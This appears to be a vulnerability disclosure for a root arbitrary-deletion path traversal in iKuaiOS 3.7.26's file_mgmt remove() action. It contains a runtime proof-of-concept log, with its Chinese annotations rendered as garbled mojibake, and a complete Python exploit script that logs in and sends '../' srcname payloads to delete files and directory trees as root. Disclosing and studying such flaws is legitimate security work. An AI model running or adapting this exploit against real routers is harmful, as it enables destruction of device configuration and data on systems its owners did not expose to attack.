# iKuaiOS 3.7.26 â file_mgmt remove path traversal, root arbitrary deletion (CAN-2026-2045955)

## Description (as submitted to MITRE)

iKuaiOS 3.7.26 Build202609111743: the file_mgmt FUNCAPI script's remove() passes srcname to rm -r with no name validation (sibling actions rename/newdir/newfile all validate), so ../ traversal from the USB-share subdirectory deletes ANY file or directory as root. Runtime three-state PoC against the official build image (S0/S1/S2/S3); /tmp canary file and directory tree both removed. CVSS 3.1 6.5 (7.2 considering config-db destruction). Vendor notified 2026-11-30.

---

## Runtime PoC evidence

```
=== iKuai 3.7.26 Build202609111743 â file_mgmt remove() ä»»ææä»¶å é¤ ä¸æå®è¯ (2026-11-29 å¤) ===

[ç¯å¢] ikuai_qemu å®¹å¨ï¼qemu-system-x86_64 å¼å¯¼æ­£ç 3.7.26 éåï¼ï¼guest 10.0.2.15:80ï¼
å®¹å¨å socat/python3 åè¯·æ±ï¼åç½®æ¡ä»¶æ¨¡æï¼USB æä»¶å±äº«å¯ç¨ï¼/etc/disk_user/sub å­å¨ï¼ã

[S0] ééå + ä¸å­å¨å
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"notexist.txt"}}
-> {"Result":30000,"ErrMsg":"Success"}   ï¼æ å¯ä½ç¨ï¼

[S1] åç®å½æ­£å¸¸å é¤ï¼å¯¹ç§ï¼API çå®æ§è¡ rmï¼
POST /Action/call {"func_name":"file_mgmt","action":"newfile","param":{"path":"/sub","newname":"normal.txt"}}
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"normal.txt"}}
-> both {"Result":30000,...}ï¼äºå ls /etc/disk_user/sub/ = ç©ºï¼normal.txt å·²å ï¼â

[S2] éåå é¤ä»»ææä»¶ â
PRE : /tmp/canary_rm_test å­å¨ï¼cat å¯è¯», 42Bï¼
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"../../../tmp/canary_rm_test"}}
-> {"Result":30000,"ErrMsg":"Success"}
äºå: cat /tmp/canary_rm_test -> "cat: can't open: No such file or directory"  â root å é¤ â

[S3] éåéå½å é¤ç®å½æ  âï¼rm -rï¼
PRE : /tmp/canary_dir/secret/data.txt ("TOPSECRET")
POST /Action/call {"func_name":"file_mgmt","action":"remove","param":{"path":"/sub","srcname":"../../../tmp/canary_dir"}}
-> {"Result":30000,"ErrMsg":"Success"}
äºå: ls /tmp/canary_dir -> "No such file or directory"  â æ´æ£µç®å½æ æ¶å¤± â

[æ ¹å ] /usr/ikuai/function/file_mgmtï¼bashï¼ç» /etc/ikcommon åæä»¶ loader ååï¼:
  remove(){ __entry_dir; srcname=$(url_decode "$srcname");
            if ! rm -r "$srcname";then ... }   â srcname æ  __check_valid_name1/2 æ ¡éª
  å¯¹æ¯ï¼rename() ç¨ name1(ç¦/)ãnewdir/newfile ç¨ name2(ç¦ /$;*()!&)ï¼remove() å¨æ ã
  cd /etc/disk_user$path åªçº¦æ"å·¥ä½ç®å½"ï¼srcname ç¸å¯¹è·¯å¾ ../ å¯éé¸è³ä»»æä½ç½®ã
  æ¡æ¶å¨å±å­ç¬¦é»ååï¼$;|&'" ç©ºæ ¼ ç­ï¼ä¸æ¦ "." ä¸ "/" â ../../ ééçéã

[é´æ] post-authï¼æªç»å½è°ç¨å¨é¨ action è¿å 10014 no login authenticationï¼

[æ¥é] CVE-2026-78799ï¼PRISMI-Team, â¤3.7.23 Ent/â¤4.0.304-beta Freeï¼= "authorized path
  traversal RCE"ï¼628B å¬åæ ç«¯ç¹/æ åæ°/æ  PoCãæ¬ finding = 3.7.26ï¼æ´æ°äºå¶ä¸éï¼
  çå·ä½ sinkï¼file_mgmt remove() srcname å é¤åè¯­ï¼éå¶ç¬¼ç» RCE æè¿°ï¼ï¼å·²å¨ MITRE
  æäº¤ä¸­æ¾å¼å¼ç¨å¹¶ä½åºåè¯´æã
```

## PoC script

```
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iKuai (iKuai8) 3.7.26 Build202609111743 - Authenticated root arbitrary file/directory deletion
===============================================================================================
func_name=file_mgmt, action=remove: the "srcname" parameter is passed to
`rm -r "$srcname"` after `cd /etc/disk_user$path` WITHOUT any of the name
validations the sibling actions apply (rename uses __check_valid_name1,
newdir/newfile use __check_valid_name2).  A relative `../` path escapes the
disk-sharing root and deletes ANY file or directory as root (rm -r = recursive).

Precondition: the USB-disk file-sharing feature is in use (i.e. /etc/disk_user
exists with at least one subdirectory), which is the normal state whenever that
feature is configured.

Chain:
  1. POST /Action/login   {"username":"admin","passwd":<md5hex>,"remember":false}
  2. POST /Action/call    {"func_name":"file_mgmt","action":"remove",
                           "param":{"path":"/<existing-subdir>",
                                    "srcname":"../../../tmp/<target>"}}

Framework note: the global HTTP-parameter blacklist blocks `$ ; | & ' " space
\\n \\r backtick backslash` but NOT "." or "/", so `../` travels intact.

Three-state PoC (see evidence_20261129.txt):
  S0 non-traversal + nonexistent name  -> no effect
  S1 same-directory delete via newfile/remove -> file deleted (API really runs rm)
  S2 traversal delete of /tmp/canary_rm_test -> root deletes file
  S3 traversal delete of /tmp/canary_dir (tree) -> rm -r removes whole tree

Dedup: CVE-2026-78799 (PRISMI-Team) is a generic "authorized path traversal RCE"
against <= 3.7.23 Ent / <= 4.0.304-beta Free with no endpoint/parameter detail.
This finding targets 3.7.26 Build202609111743 (newer than their ceiling) with a
specific sink (file_mgmt remove -> rm -r) and a deletion primitive.

Stdlib only. Use only against devices you are authorized to test.
"""
import argparse
import hashlib
import http.cookiejar
import ipaddress
import json
import sys
import urllib.error
import urllib.parse
import urllib.request


def is_private(host: str) -> bool:
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except ValueError:
        return host.endswith(".local")


def main():
    ap = argparse.ArgumentParser(description="iKuai 3.7.26 file_mgmt remove() root deletion")
    ap.add_argument("--target", required=True, help="http://host[:port]")
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--path", default="/sub", help="existing subdir under /etc/disk_user")
    ap.add_argument("--srcname", default="../../../tmp/canary_rm_test",
                    help="traversal target (relative to the disk-sharing subdir)")
    ap.add_argument("--canary", default=None,
                    help="run the S1/S2/S3 canary flow (must run on the target with root)")
    ap.add_argument("--authorized", action="store_true",
                    help="confirm you are authorized (required for non-private targets)")
    args = ap.parse_args()

    host = urllib.parse.urlparse(args.target).hostname or ""
    if not is_private(host) and not args.authorized:
        sys.exit("[!] target is not private/loopback; rerun with --authorized only if you "
                 "have explicit permission to test this host.")

    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

    def post(path: str, obj) -> bytes:
        req = urllib.request.Request(args.target.rstrip("/") + path,
                                     data=json.dumps(obj).encode(),
                                     headers={"Content-Type": "application/json"})
        return op.open(req, timeout=15).read()

    login = post("/Action/login", {"username": args.user,
                                   "passwd": hashlib.md5(args.password.encode()).hexdigest(),
                                   "remember": False})
    print("[1] login ->", login[:80])

    call = {"func_name": "file_mgmt", "action": "remove",
            "param": {"path": args.path, "srcname": args.srcname}}
    print("[2] remove traversal ->", post("/Action/call", call)[:80])
    print("[*] verify: the target file/directory should no longer exist on the device.")


if __name__ == "__main__":
    main()
```
